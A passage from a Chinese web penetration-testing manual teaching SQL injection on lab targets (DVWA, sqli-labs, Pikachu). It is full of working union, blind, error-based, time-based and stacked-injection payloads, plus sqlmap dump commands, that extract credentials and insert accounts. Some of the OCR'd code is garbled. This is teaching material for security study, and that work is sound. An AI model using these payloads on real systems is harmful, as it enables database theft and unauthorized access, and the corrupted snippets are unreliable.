Setup/Reset DB 

User ID: 

Submit 

First name:1 

Surname:root@1ocalhost:dvwa5.7.33-0ubuntu0.16.04.1 

Brute Force 

Command Injection 

CSRF 

File Inclusion 

File Upload 

Insecure CAPTCHA 

SQL Injection (Blind) 

Weak Session IDs 

XSS (DOM) 

# More Information

如果你想一次打印多个敏感信息可以使用 group_concat()把查询的函数写人里 

0x3A是：这个符号的十六进制 在 mysql里会自动转成符号： 

![](image_渗透测试手册WEB安全漏洞/d98e7750b1ea79f3f4c9357bfb1a89364e4fb3f1f833dce4a58691cc76aca919.jpg)


知道当前库是 dvwa 

# 1.13.4. 联合查询注入通过 information_schema 获取表

在黑盒的情况下是不知道当前库有什么表的，可以通过 mysql自带的 information_schema 查询当前库的 表。 

查询当前库的表 limit 1 相当于 limit 1,1表示显示第一个 1改成 2 就是第二个 如此类推 第一个表 

-1' union select 1,(select TABLE_NAME from information_schema.TABLES where TABLE_SCHEMA=database() limit 1)--+ 

第二个表 

-1' union select 1,(select TABLE_NAME from information_schema.TABLES where TABLE_SCHEMA=database() limit 1,2)--+ 

![](image_渗透测试手册WEB安全漏洞/f9e507c48eae04c80f5f64e2a89f0ea63efac9986985bf54bec176073ff6be4a.jpg)


# 1.13.5. 联合查询注入通过 information_schema 获取字段

同样的查询字段也可以通过内置库 information_schema 里的 COLUMNS 

这个表记录所有表的字段。通过 COLUMNS查询 users表的字段。 

获取 users表第一个字段名 

-1' union select 1,((select COLUMN_NAME from information_schema.COLUMNS where TABLE_NAME='users limit 1))--+ 

获取 users表第二个字段名 

-1' union select 1,((select COLUMN_NAME from information_schema.COLUMNS where TABLE_NAME='users' limit 2,1))--+ 

获取 users表第三个字段名 

-1' union select 1,((select COLUMN_NAME from information_schema.COLUMNS where TABLE_NAME='users limit 3,1))--+ 

![](image_渗透测试手册WEB安全漏洞/c079d7a66ff47db1a03fe0b1d2b83fe16c7f8a565d119680ef2a255f8b857398.jpg)


# 1.13.6. 通过联合查询表里的内容

通过以上的黑盒查询 获取库名、表名、字段、那么就可以查询某个表的内容。 

-1' union select 1,(select group_concat(user,0x3a,password) from users limit 1)--+ 

![](image_渗透测试手册WEB安全漏洞/5f3b4426455d0eb07fb6b2430551d7d5a895a321c372f3dd7726c0fb77f034df.jpg)


# 1.14. boolean 布尔型盲注入

在页面中不会显示数据库信息，一般情况下只会显示对与错的内容。 

代码分析 加深印象 

![](image_渗透测试手册WEB安全漏洞/cb04253f50a22e4c286584dd2acd0caf6395c4a947d080d0a05b332678eed44e.jpg)


接收 id 的值，直接带入查询，如果存在即返回 users is exists in the database 

否则显示 users id is missing 像这种只有正确与错误页面。页面不会显示数据库里任何内容，如果存在 注入，成为盲注入。 

盲注入的方式有两种：一种是布尔型盲注入，另外一种是延时注入。 

# 1.14.1. 判断盲注入

输入 SQL 注入检测语句 判断页面是否不一样，如果不一样大概会存在 SQL 注入漏洞 1'and $1 \ ' = \ '$ 一样 1'and $1 \ ' = \ ' 2$ 不一样，如果输入检测语句页面没有任何改变可以使用延时语句进行检测 1'and sleep(10)--+ 函数 sleep() 在 mysql 是延时返回的意思 以秒为单位 sleep(10) 即延时 10 秒执行。 

![](image_渗透测试手册WEB安全漏洞/3a29d21ee1fa875844b261bde25c6a123079b2c178f45acfe4c1cd83cdcd450b.jpg)


![](image_渗透测试手册WEB安全漏洞/52e53bff16a54f9418d522c2bdce4ad211d7528631e96f33ccea116262a5fb97.jpg)


通过这两个检测方法的判断，可以确定存在 SQL注入漏洞。 

# 1.15. boolean 布尔型注入攻击

布尔型注入攻击，因为页面不会返回任何数据库内容，所以不能使用联合查询将敏感信息显示在页面，但 是可以通过构造 SQL语句，获取数据。 

布尔型盲注入用到得 SQL 语句 select if $( 1 { = } 1 , 1 , 0 )$ ) if()函数在 mysql是判断，第一个参数表达式，如果 条件成立，会显示 1，否则显示 0。 $1 { = } 1$ 表达式可以换成构造的SQL 攻击语句。 

$_ { 1 } '$ and if $\cdot ( 1 { = } 1 , 1 , 0 ) - - +$ 页面返回正常，这个语句实际上是 1’and 1，真 and真 结果为真，1是存在记录 的。所以返回正确页面。 

![](image_渗透测试手册WEB安全漏洞/5a0d73a096c70f633b4559d1028c1d9b2e1fd1641190177c5e406f39b193a339.jpg)


$_ { 1 } '$ and i $\mathrm { ~ f ~ } ( 1 { = } 2 , 1 , 0 ) { \ = } - +$ 页面返回错误，这个语句就是 1’and 0 ，真 and假 结果为假，整个 SQL ID的 值也是 0 所以没有记录，返回错误页面。 

![](image_渗透测试手册WEB安全漏洞/69b3c11859ba6c281c97eb0c3a887b7f04b4e7dc043cac281f80375512503a30.jpg)


![](image_渗透测试手册WEB安全漏洞/1ae10577a4d8b6637f69cb645b6c7922794ae327b18a649abfc3cc2dc4c4931b.jpg)


# 1.15.1. 布尔型盲注入获取数据库敏感信息

在黑盒的环境下，通过构造 SQL注入语句，根据页面的特征确定获取敏感信息。 

布尔型盲注入用到的函数 

SUBSTRING()字符串截取，第一个参数是字符串，第二个参数是开始截取 第三三个是截取的长度。 

select database()查询当前库 

![](image_渗透测试手册WEB安全漏洞/d00683c1a2ca82e56461eb4ecc2df855923a1c9489f5f9bed546a7df1dac86de.jpg)


通过 substring 截取截取长度 

![](image_渗透测试手册WEB安全漏洞/faf0b7c3c57ee15d23f0e6b4e94891cb458c7ecb593b26ea30eed45d7b6148ca.jpg)


接着再用 if 函数进行构造 select if(SUBSTRING(database $( ) , 1 , 1 ) = ^ { \circ } \mathrm { d } ^ { \prime } , 1 , 0 )$ ) 判断数据库第一个字是不是 字符 d，如果是返回 1 否则返回 0 。 

![](image_渗透测试手册WEB安全漏洞/1d3d6bf223306bd311670700f1f1dae4cc3cc1430a9e59dbbf5518379a5cf5dd.jpg)


接着判断第二个字符。将 substring第二个参数写成 2 因为要截取第二个字符 

select if(SUBSTRING(database $( ) , 2 , 1 ) = \mathrm { ^ { \circ } v ^ { \prime } } , 1 , 0 )$ 第二个字符为v。如此类推。再后拼接字符就是完整的 库名。 

![](image_渗透测试手册WEB安全漏洞/eed5194d8660e229716629056b29f7ee458584a03f8056ae9937f582b087e41b.jpg)


# 1.16. 在黑盒模式下布尔型注入

在上面详细了说了布尔型盲注入的原理，在黑盒的模式下进行测试。 

首先判断注入，判断完注入就获取数据库的长度，得到长度再查询库名，通过库名再查询表，接着通过表 查询字段，最后查询某表指定的数据。 

# 1.16.1. 布尔型忙注入查询长度

要查询当前库名，首先确定要查询数据库的长度，再通过截取字符进行对比。 

```txt
1' and if(length(database)=4,1,0)-+ 
```

![](image_渗透测试手册WEB安全漏洞/39d16f5ead22f6edf6bf6dbe788a04ac638dd12338cf73d366325e13438b55c1.jpg)


判断库名的长度为 4，截取第一个字符再进行判断 

0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz.@_ 

每次都要与这些字符进行判断。最后得到 d 

1' and if(substring(database(),1,1)='d',1,0)--+ 

![](image_渗透测试手册WEB安全漏洞/68ce741def01ea68aa2b234acef82d0fd941c399d4902a7987f7e5f8c2a2beaf.jpg)


a = "0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz.@_" 

for x in a: 

print(x) 

.抓包发送到测试模块 选择 Cluster boomb模式 设置两个变量。 

![](image_渗透测试手册WEB安全漏洞/b6c3cc1679de8b99319253a1d4f321ba85f380cfed7aebc70a2fe10258066f1d.jpg)


变量 1 获取设置长度为 4 ，变量2 设置导入字典 payload.txt 提交攻击。 

![](image_渗透测试手册WEB安全漏洞/9022d97c4a24ade3f23a0cfcb5e56576996160f78e85fcf464859ece1e55e9b3.jpg)


拼接字符得到 dvwa库名 

# 得到库名接着获取表名

1'and if(substring((select TABLE_NAME from information_schema.TABLES where TABLE_SCHEMA=database() limit 1),1,1)='g',1,0)--+ 

# 抓包设置分别设置单个变量

![](image_渗透测试手册WEB安全漏洞/c2d45208b05e6330c7a58eb97838c2b60ee9c711eda1c63d078128feacd93b54.jpg)


开启攻击获取表名 guestbook users 

![](image_渗透测试手册WEB安全漏洞/3c2f694c576ee51cdf1b7539a49687aa7635d919ed455ee5bec0dc0865284a40.jpg)


得到表名之后 获取字段名 在用 burpsuite抓包修改变量 

1'and if(substring((select COLUMN_NAME from information_schema.COLUMNS where TABLE_NAME='users limit $1 , 1 ) , 1 , 1 ) = \mathrm { ^ { \circ } u ^ { \prime } } , 1 , 0 ) \mathrm { ^ { \circ - + } }$ 

当前库的表的第一个列字符是否等于 u 如果等于u 返回正则页面 否则返回错误页面。 

select $^ *$ from users where user_id=1 and if(substring((select COLUMN_NAME from information_schema.COLUMNS where TABLE_NAME='users' and TABLE_SCHEMA=database() limit $0 , 1 ) , 1 , 1 ) = \mathrm { ~ u ~ } ^ { , } , 1 , 0 )$ ; 

![](image_渗透测试手册WEB安全漏洞/65431f381e7fd12ea582c9262336273769a7622a68b0416b4c2857f9fa117e61.jpg)


![](image_渗透测试手册WEB安全漏洞/eb9876d080ed6e124bd728fee1b07cbb3c07b16b4153775a996caebbcaed90f8.jpg)


获取 users表的字段 

![](image_渗透测试手册WEB安全漏洞/fad58d248660b2748cbe9a12203375ce7b452652bd9b49134f4a4c71309cb17f.jpg)


最后获取账号和密码 

# 首先判断查询账号和密码的长度

1'and if((SELECT LENGTH(CONCAT(user,0x3a,PASSWORD)) from users limit 1)=38,1,0)--+ 

![](image_渗透测试手册WEB安全漏洞/e503e9a11ed95256cfbaddd7f1ea396d3e35d4fdba6a52454b597b1c3c65f121.jpg)


使用 burpsuie获取账号和密码 

![](image_渗透测试手册WEB安全漏洞/226cb6ca508b93898310681090b493ee6e59fe903dc4eb99ad735363cf393a87.jpg)


1'and if(substring((select CONCAT(user,0x3a,PASSWORD) from users limit 1),1,1)='a',1,0)--+ burpsuite 抓包修改值 提交测试。 

![](image_渗透测试手册WEB安全漏洞/80fe6600377384833658144453d7a3512bc0139ebda26633f13b828476e918a7.jpg)


# 得到账号和密码

![](image_渗透测试手册WEB安全漏洞/52513e3a7963e86fdde7d5d60c57149de89ab5d92abc6d8e175ebc5979939bd5.jpg)


最后整理结果得出 admin:5f4dcc3b5aa765d61d8327deb882cf99 

# 1.17. 报错注入

数据库显错是指，数据库在执行时，遇到语法不对，会显示报错信息，例如语法错语句 select' 

11064 - You have an error in your SQL syntax; check the manual that corresponds to your MySQL 

server version for the right syntax to use near ''' at line 1 

![](image_渗透测试手册WEB安全漏洞/20763ca77587264b89bc415725e0e535a72774df8c0df61e0b6630f1fb78a298.jpg)


程序开发期间需要告诉使用者某些报错信息 方便管理员进行调试，定位文件错误。特别 php在执行 SQL语 句时一般都会采用异常处理函数，捕获错误信息。 

在 php 中 使用 mysql_error()函数。如果 SQL 注入存在时，会有报错信息返回，可以采用报错注入。 

![](image_渗透测试手册WEB安全漏洞/591fa2abc4ec9d213440bc4677f57c1d25311ae184bc8144d081a3f847e17edb.jpg)


# 1.17.1. 从代码中分析 SQL 报错注入

打开 dvwa分析语句 

![](image_渗透测试手册WEB安全漏洞/104826eb4eb207c25b97347fc542be94ce1a0b7a57e70e6e76a911df4fec67d3.jpg)


如果语法错误，msqli_error()、mysqli_connect_error()会将语法错误信息 显示到页面上。 

# 1.17.2. SQL 报错注入攻击

判断是否存在报错注入 输入单引号 如果报错有可能存在报错注入，如果拼接 SQL 语句带入到 mysql执行 即存在报错注入。 

输入 1'and info()--+ 显示当前库，原理是 

SELECT first_name, last_name FROM users WHERE user_id = '1' and info()-- 

会报错显示当前库不存在这个函数 这样当前库名就显示在页面上。 

# 错误

SQL查询： 

![](image_渗透测试手册WEB安全漏洞/7c74a94c718bb3ea4f5074ea8738ccab0c99d8097b3ed1789f68784ba8f3fd44.jpg)


SELECT first_name,1ast_name FROM users WHERE user_id $=$ '1'and info() LIMIT0,25 

MySQL返回： 

![](image_渗透测试手册WEB安全漏洞/c684b602003e4239670ce167de5e85fef4e8fa7580f5242d16d9527694d96bf8.jpg)


#1305-FUNCTION dvwa.info doesnot exist 

# 1.17.3. 报错注入获取数据库敏感信息

输入构造的攻击语句 页面返回数据库信息 

1'and (updatexml(1,concat(0x7e,(select user()),0x7e),1))--+ 

![](image_渗透测试手册WEB安全漏洞/45a2292c1d69d6d15f05fe58b0df6448d57046e9955d28ecca65737410b63d32.jpg)


把 user()替换成其他的函数 version() 、database() 就能得到 mysql 得版本信息和当前库名。 

![](image_渗透测试手册WEB安全漏洞/18d2eca3cd820bad7e217d1f9d93f4d43014a6cf64c6c7adeb9980aa196c9201.jpg)


![](image_渗透测试手册WEB安全漏洞/725eae6fae97ea88c2a7a5c644dd6f446910799e8e379efc1f1dcdaf7ac4e863.jpg)


XPATH syntax error:'~5.7.33-0ubuntu0.16.04.1~ 

但是采用 updatexml报错函数 只能显示 32长度的内容，如果获取的内容超过 32字符就要采用字符串截取 方法。每次获取 32个字符串的长度。 

除了 updatexml函数支持报错注入外，mysql还有很多函数支持报错。 

1.floor() 

select * from test where id=1 and (select 1 from (select count(),concat(user(),floor(rand(0)2))x from information_schema.tables group by x)a); 

2.extractvalue() 

select * from test where id=1 and (extractvalue(1,concat(0x7e,(select user()),0x7e))); 

3.updatexml() 

select $^ *$ from test where id=1 and (updatexml(1,concat(0x7e,(select user()),0x7e),1)); 

4.geometrycollection() 

select $^ *$ from test where id=1 and geometrycollection((select $^ *$ from(select $^ *$ from(select user())a)b)); 

5.multipoint() 

select $^ *$ from test where id=1 and multipoint((select $^ *$ from(select $^ *$ from(select user())a)b)); 

6.polygon() 

select $^ *$ from test where id=1 and polygon((select * from(select * from(select user())a)b)); 

7.multipolygon() 

select * from test where id=1 and multipolygon((select * from(select * from(select user())a)b)); 

8.linestring() 

select $^ *$ from test where id=1 and linestring((select $^ *$ from(select $^ *$ from(select user())a)b)); 

9.multilinestring() 

select * from test where id=1 and multilinestring((select $^ *$ from(select * from(select user())a)b)); 

10.exp() 

select $^ *$ from test where id=1 and exp(~(select $^ *$ from(select user())a)); 

# 1.18. 在黑盒模式下的报错注入

在黑盒模式下的报错注入 首先获取当前库，通过库获取表名，接着通过表名获取字段，最后获取字段内容。 

# 1.18.1. 报错注入得到库名

注入以后语句均可获取库名 

1' and info()--+ 

1'and (updatexml(1,concat(0x7e,(select user()),0x7e),1))--+ 

得到库名 dvwa 

# 1.18.2. 报错注入获取 mysql 账号和密码

获取账号和密码需要 root用户才有足够大的权限 

select authentication_string from mysql.user limit 1; 

select(updatexml(1,concat(0x7e,(select (select authentication_string from mysql.user limit 1 )),0x7e),1)) 

select(updatexml(1,concat(0x7e,(select (substring((select authentication_string from 

mysql.user limit 1),32,40))),0x7e),1)) 

# 1.18.3. 报错注入获取表名

通过 mysql 内置库 information_schema 通过构造 SQL 语句查询获取表名 

采用 floor报错并不会存在长度问题 

查询第一个表名 

1'and(select 1 from(select count(*),concat((select (select (SELECT distinct concat(0x7e,table_name,0x7e) FROM information_schema.tables where table_schema=database() LIMIT 0,1)) from information_schema.tables limit 0,1),floor(rand $( 0 ) * 2 )$ ))x from information_schema.tables group by x)a)--+ →e白 wws 火狐官方站点新手上路常用网址 

将 LIMIT 0,1 改成 1,1 表是第二个表名 

1'and(select 1 from(select count(*),concat((select (select (SELECT distinct concat(0x7e,table_name,0x7e) FROM information_schema.tables where table_schema=database() LIMIT 1,1)) from information_schema.tables limit 0,1),floor(rand $( 0 ) * 2 )$ ))x from information_schema.tables group by x)a)--+ 

![](image_渗透测试手册WEB安全漏洞/47cf866df64e3ca09a3cfaa3822d8d576a1fdd43006670bd8a40a8891ed9e759.jpg)


# 1.18.4. 报错注入获取字段

在获取表名之后就可以获取字段名，如获取 usrs的字段名 

获取第一个字段名 

1'and(select 1 from(select count(*),concat((select (select (SELECT distinct concat(0x7e,column_name,0x7e) FROM information_schema.columns where table_name $\mathrel { \mathop : } \overrightarrow { \mathbf { \zeta } }$ users' LIMIT 0,1)) from information_schema.tables limit 0,1),floor(rand $( 0 ) * 2 )$ )x from information_schema.tables group by x)a)--+ 

![](image_渗透测试手册WEB安全漏洞/ec72b88bd7d7245e85df49672f017bb97c8edf610124c5c6e0e0b69405265615.jpg)


# 获取第二个字段名

1'and(select 1 from(select count(*),concat((select (select (SELECT distinct concat(0x7e,column_name,0x7e) FROM information_schema.columns where table_name='users' LIMIT 1,1)) from information_schema.tables limit 0,1),floor(rand $( 0 ) * 2 )$ )x from information_schema.tables group by x)a)--+ 

![](image_渗透测试手册WEB安全漏洞/15bb0c18410a9a71900540ec2038cdc6620c4499bed72c8e78581522efccb911.jpg)


可以使用 burpsuite 批量对字段批量获取，首先抓包，修改变量，设置匹配规则。 

![](image_渗透测试手册WEB安全漏洞/75402e61acdb8dd97cc5dc869aca74a39b5e521e7fd2c50b9c4cef6a0dd30a39.jpg)


# Burp Suite Professional v2020.1-Temporary Project-licensed to surferxyz

![](image_渗透测试手册WEB安全漏洞/52fe7078b781b95036158a64b7281ab59638f1cd1c07ff9ec0effaf4927e2dea.jpg)


开启攻击 

![](image_渗透测试手册WEB安全漏洞/fe8b03e367ecb1613a091db7ebb32e61b234dbabb56845de2d39d04cb57065d1.jpg)


# 1.18.5. 报错注入获取某表某段内容

现在已经获取 users表的名字和它的字段名，接下来可以对内容进行查询。 

1'and(select 1 from(select count $( \ast )$ ,concat((select (select (SELECT distinct concat( $\mathrm { 0 x 2 3 }$ ,user, $0 \mathrm { { x } 3 a }$ ,password, $0 \mathrm { x 2 3 }$ ) FROM users limit 0,1)) from information_schema.tables limit 0,1),floor(rand $( 0 ) * 2 )$ ))x from information_schema.tables group by x)a)--+ 

![](image_渗透测试手册WEB安全漏洞/fef721fec32f25545b659e78b330175b57a158baaa9fa742fa6176bd56c3300d.jpg)


如果存在多个用户 把 limit 0,1 改成 1,1 如此类推知道获取最后一个用户为止 使用 busrpsuite 对用户获取 

![](image_渗透测试手册WEB安全漏洞/112876447166b7695cdd4f16c42b241a4607d69683a305510d79d568404dc80d.jpg)


设置数量 再设置过滤网页响应内容。 

![](image_渗透测试手册WEB安全漏洞/d0db27878e536b15bc8966569bf3f8707ca0d86309f68e5b252ce1470f1170a8.jpg)


获取库里 users表所有用户的账号和密码。 

# 1.19. SQL 注入进阶

# 1.19.1. 时间注入

时间注入又名延时注入，属于盲注入的一种，通常是某个注入点无法通过布尔型注入获取数据而采用一种 突破注入的技巧。 

在 mysql里 函数 sleep() 是延时的意思，sleep(10)就是 数据库延时10秒返回内容。判断注入可以使用 'andsleep(10) 数据库延时10秒返回值 网页响应时间至少要10秒 根据这个原理来判断存在SQL时间注 入。 

mysql 延时注入用到的函数 sleep() 、if()、substring() 

select if(2>1,sleep(10),0) 2>1 这个部分就是你注入要构造的 SQL 语句。 

select if(length(database())>1,sleep(5),0) 这个就是查询当前库大于 1 就会延时 5 秒执行。 

-1' or if(length(database())>1,sleep(5),0)-- $^ +$ 可以看到网页是大于五秒返回。根据这个原理 $\mathrm { n } { > } 1$ n 不延时就能确定当前数据库的长度了。 

![](image_渗透测试手册WEB安全漏洞/8a6dce07b9aad8b8281ad37706fc1b53dc9892e33e692796c7fec9653186f972.jpg)


如果想要获取数据内容 可以用截取字符再再进行字符对比 如果相同就进行延时。这样就能获取字符接着 再拼接就是当当前库的内容。 

# 1.19.2. 时间注入代码分析

在页面中分析源码 直接获取 name 带进数据库进行查询，但是是否存在记录页面返回都一样。 

![](image_渗透测试手册WEB安全漏洞/edf10d7bf757a9e13ebd77ca60429743460c7f8ab7cb2caf7c4d918a969dd3b0.jpg)


在黑盒模式下可以使用 sqlmap对注入检测。sqlmap支持多种数据库注入，而且支持多种注入方式。 

采用时间注入 

sqlmap -u 

"http://192.168.0.134/06/vul/sqli/sqli_blind_t.php?name=1&submit=%E6%9F%A5%E8%AF%A2" -p name 

-v 1 --technique=T 

-u 表示检测的 url 

-p 指定的检测参数 

-v 显示调试模式 

--technique $\mathrel { \mathop = } \mathrm { T }$ 检测方法为时间注入 

![](image_渗透测试手册WEB安全漏洞/2ea8f7bb20c784aef2a2144d1c01955cb6846bf5c0f0e9e4a0ce8dda9bee4bbc.jpg)


sqlmap检测为时间注入 接下来进行 通过这个注入获取数据库的名 用户权限，表 字段等敏感信息的获取。 

使用 sqlmap 

sqlmap -u 

"http://192.168.0.134/06/vul/sqli/sqli_blind_t.php?name=1&submit=%E6%9F%A5%E8%AF%A2" -p name 

-v 1 --technique=T --current-user --current-db --batch 

--current-user 获取用户 

--current-db 当前库 

--batch 使用默认模式 自动 y 

![](image_渗透测试手册WEB安全漏洞/f12bdb71060c8c016a7dde0cf2f1595402366b14cc9e2c18183aceb66cea2d8a.jpg)


# 获取表 -D 指定数据库 --tables获取表

sqlmap -u 

"http://192.168.0.134/06/vul/sqli/sqli_blind_t.php?nam $\Bumpeq$ 1&submit=%E6%9F%A5%E8%AF%A2" -p name -v 1 --technique $\mathrm { = T }$ --tables -D pikachu --batch 

![](image_渗透测试手册WEB安全漏洞/f7c42ecdbd060c33e1d835191ffba59da77f4938f66b35b29f8bae8287a8a476.jpg)


# 获取字段

在 sqlmap --columns 获取字典 -T 某个表 

sqlmap -u 

"http://192.168.0.134/06/vul/sqli/sqli_blind_t.php?name $\ulcorner$ 1&submit=%E6%9F%A5%E8%AF%A2" -p name -v 1 --technique=T --columns -T users $- \mathrm { D }$ pikachu --batch 

![](image_渗透测试手册WEB安全漏洞/6c39bdc9b6a449a7ae178eb983cf9be57f9bbf6f91684822a554c4aa8dd829bf.jpg)


sqlmap查询账号和密码 

sqlmap -u 

"http://192.168.0.134/06/vul/sqli/sqli_blind_t.php?name=1&submit=%E6%9F%A5%E8%AF%A2" -p name -v 1 --technique $\mathrm { = T }$ --dump -C "id,username,password" -T users $- \mathrm { D }$ pikachu --batch 

--dump 导出数据 

-C 指定查询的字段 

![](image_渗透测试手册WEB安全漏洞/0570115b69cad1104266f3b8f508ad653fc7ba74a312a6f32f0af76581ec0e46.jpg)


使用 sqlmap很容易就能把时间注入的数据注入查询出来。 

# 1.19.3. 堆叠注入

堆叠查询：堆叠查询可以执行多条 SQL语句，语句之间以分号(;)隔开，而堆叠查询注入攻击就是利用此特 点，在第二条语句中构造要执行攻击的语句。 

在 mysql 里 mysqli_multi_query 和 mysql_multi_query 

这两个函数执行一个或多个针对数据库的查询。多个查询用分号进行分隔。 

但是堆叠查询只能返回第一条查询信息，不返回后面的信息。 

select version();select database() 

堆叠注入的危害是很大的 可以任意使用增删改查的语句，例如删除数据库 修改数据库，添加数据库用户。 

# 1.19.4. 堆叠注入代码分析

靶场启动 sudo docker run -dt --name sqli -p 7766:80 acgpiano/sqli-labs 

在堆叠注入页面中，程序获取 get参数的 id ，使用 mysqli的方式进行数据查询，在执行语句时候使用了 mysqli_multi_query 函数处理 sql 语句，导致存在堆叠注入。 

进入 docker 容器 


sudo docker exec -ti sqli /bin/bash


```txt
1. if (isset ($GET['id'])))
2. {
3. $id=$GET['id'];
4. //logging the connection parameters to a file for analysis.
5. $fp=fopen('result.txt','a');
6. fwrite($fp, 'ID': $$id.'.n');
7. fclose($fp);
8. // connectivity
9. // mysql connections for stacked query examples.
10. // mysql connections for stacked query examples.
11. $conl = mysql_connect(Shost, $dbuser, $dbpass, $dbname);
12. // Check connection
13. if (mysql_connect_errno($conl))
14. {
15. echo "Failed to connect to MySQL: ". mysql_connect_error();
16. }
17. else
18. {
19. @mysql_select_db($conl, $dbname) or die ("Unable to connect to the database: $dbname");
20. }
21. 
22. 
23. 
24. $sql="SELECT * FROM users WHERE id=$id" LIMIT 0.1";
25. // execute multi query */
26. if (mysql_select_query($conl, $conl)) 
27. {
28. 
29. 
30. // store first result set */
31. if ($result = mysql_store_result($conl))
32. {
33. if ($row = mysql_fetch_row($result))
34. {
35. echo "<font size="5" color="#00FF00>";
36. printf("YourUsername is: %s", $row[1]);
37. echo "<br>";
38. printf("Your Password is: %s", $row[2]);
39. echo "<br>";
40. echo "/font>";
41. }
42. // mysql_free_result($result);
43. }
44. // print divider */
45. if (mysql_more_results($conl))
46. { 
```

# 1.19.5. 堆叠注入的利用

使用 id=1' and 1=2--+ id=1' and 1=1--+先确定是否存在注入。接着使用使用堆叠语法进行检测。 

-999' union select 1,2,(select group_concat(TABLE_NAME) from information_schema.TABLES where TABLE_SCHEMA=database() limit 1)--+ 

![](image_渗透测试手册WEB安全漏洞/de9c3fd8286b21c6d84f85328489a66c4fa8100e33d442105d5e25befa31dc78.jpg)


把库里所有的表获取出来，再获取字段 

$- 9 9 9 ^ { \prime }$ union select 1,2,(select group_concat(column_name) from information_schema.columns where TABLE_NAME='users' limit 1)--+ 

![](image_渗透测试手册WEB安全漏洞/c8a328acad9605f5f568a62e8dd96d7aeb3f5cfb54ecdc3f2fdf6c6b9ea29c79.jpg)


知道表的列的情况下使用 insert into 插入语句进行增加账号。如果是管理表 直接添加管理员账号即可 登录后台。 

http://192.168.0.145:7766/Less-38/?id=1%27;INSERT%20into%20users%20values(20,%27moonsec%27,% 27123456%27)--+ 

$\scriptstyle { \mathrm { i d } } = - 9 9 9 ^ { \prime }$ ;insert into users(id,username,password)values(1000,'moonsec','123456')--+ 访问 1000即可访问到刚刚添加的账号 

![](image_渗透测试手册WEB安全漏洞/381bb8f88d846f93eccf925c4ae602724916c8f86d5accb0148e11b77d2990ca.jpg)


# 1.19.6. 二次注入攻击

二次注入漏洞是一种在 Web应用程序中广泛存在的安全漏洞形式。相对于一次注入漏洞而言，二次注入漏 洞更难以被发现，但是它却具有与一次注入攻击漏洞相同的攻击威力。 

# 二次注入原理

二次注入的原理，在第一次进行数据库插入数据的时候，仅仅只是使用了 addslashes 或者是借助 

get_magic_quotes_gpc 对其中的特殊字符进行了转义，但是 addslashes 有一个特点就是虽然参数在过滤 后会添加 “\” 进行转义，但是“\”并不会插入到数据库中，在写入数据库的时候还是保留了原来的数 据。 

在将数据存入到了数据库中之后，开发者就认为数据是可信的。在下一次进行需要进行查询的时候，直接 从数据库中取出了脏数据，没有进行下一步的检验和处理，这样就会造成SQL 的二次注入。比如在第一次 插入数据的时候，数据中带有单引号，直接插入到了数据库中；然后在下一次使用中在拼凑的过程中，就 形成了二次注入. 

# 二次注入图解

二次注入原理，主要分为两步 

第一步：插入恶意数据库 

第一次进行数据库插入数据的时候，仅仅对其的特殊字符进行转义，在写入数据库的时候还 是保留了原来的数据，但是数据的半身包含恶意内容。 

第二步：引用恶意数据 

在将数据存入到了数据库中后，开发者就认为数据是可信的。在下一次需要进行查询的时候， 直接从数据中取出了恶意数据，没有进行进一步的校验和处理。这样就会造成sqI二次注入。 

![](image_渗透测试手册WEB安全漏洞/a9593b9e534757cc1e8bdfb6fdf43dc011edec87f345e7bd7fcc8e0d952bf9fc.jpg)


# 1.19.7. 二次注入代码分析

在 sqli-lbas 24中存在二次注入。先来分析一下代码。 

if (asset(\)_POST['submit']))   
{   
# Validating the user input.....   
//\ $ucname= \$ POST['ucname']; \\(username= mysql.escape_string(\$POST['username']);
\\)pass= mysql.escape_string(\$POST['password']);
\$re_pass= mysql.escape_string(\$POST['re_password']);
echo "<font size='3' color='#FFFF00'>";
\ $sql = "select count(*) from users where username='\$ username'";
\$res = mysql_query(\$sql) or die('You tried to be smart, Try harder!!!: ('); $row =$ mysql_fetch_row(\$res);
//print_r(\(row);
if (!\\)row[0] == 0)
{
?><script>alert("The username Already exists, Please choose a different username ")</script>;  
<?php header('refresh':1, url=new_user.php');
}
else
{
if (\(pass==\$re_pass)
{
# Building up the query.......... 

mysql_escape_string 函数会将特殊字符进行过滤 如' 经过转义就成了\' 然后用 insert into 存入在数 据库中。 

在 login.php 查看源码 登录获取用 mysql_escape_string 对输入的参数进行转义 

转义之后在数据库中查找指定的账号和密码 再传入到 session里。 

```php
<?php   
<?PHP   
session_start();   
//including the MysqI connect parameters. include("../sql-connections/sql-connect.php"); 
```

```javascript
function sqlogin(){$username = mysql_real_escape_string($POST["login_user"]);$password = mysql_real_escape_string($POST["login_password"]);$$ql = "SELECT * FROM users WHERE username ='username' and password ='password'";//$$ql = "SELECT COUNT(*) FROM users WHERE username ='username' and password ='password'";$res = mysql_query($sql) or die('You tried to be real smart, Try harder!!!: (');$row = mysql_fetch_row($res);//print_r($row);if ($row[1]) {return $row[1];} else {return 0;}  
}  
$login = sqlogin();if (!$login==0)  
{$$SESSION["username"] = $login;setcookie('Auth', 1, time()+3600); /* expire in 15 Minutes */header('Location: logged-in.php');}else{?><tr><td colspan="2" style="text-align:center;"><br></p style="color:#FF0000;"/><center>  
<img src="_images/slapi.jpg"></center>  
</p></td></tr> 
```

在看 pass_change.php 源码 

```txt
if (asset(\_POST['submit']))   
{ #Validating the user input $usernames = $SESSION["username"]; $curr_pass= mysql_real_escape_string($Post['current_password']);
$pass= mysql_real_escape_string($POST['password']);
$re_pass= mysql_real_escape_string($POST['re_password']);
if ($pass==$re_pass) { $sql = "UPDATE users SET PASSWORD='pspass' where username='username' and password='curr_pass' "; $res = mysql_query($sql) or die('You tried to be smart, Try harder!!!!: ('); $row = mysql_aftected_rows(); echo "<font size=3 color='#fff00'"; echo "<center>";
if ($row==1) { echo "Password successfully updated"; } else { header('Location: failed.php'); //echo 'You tried to be smart, Try harder!!!!: ('; } else { echo "<font size="5" color="#FFF00"><center>";
echo "Make sure New Password and Retype Password fields have same value"; header('refresh:2, url=index.php'); } }?> <?php if (asset(\_POST['submit1'])) { 
```

$_SESSION['username'] 复制给$username 无任何过滤再带入 UPDATE 语句中造成注入。整个流程就是注册 用户，更改密码时会触法注入。可以看到二次注入笔记隐蔽。通常发生在更改，需要二次带入数据时提交 的功能里。 

# 1.19.8. 黑盒环境下进行二次注入测试

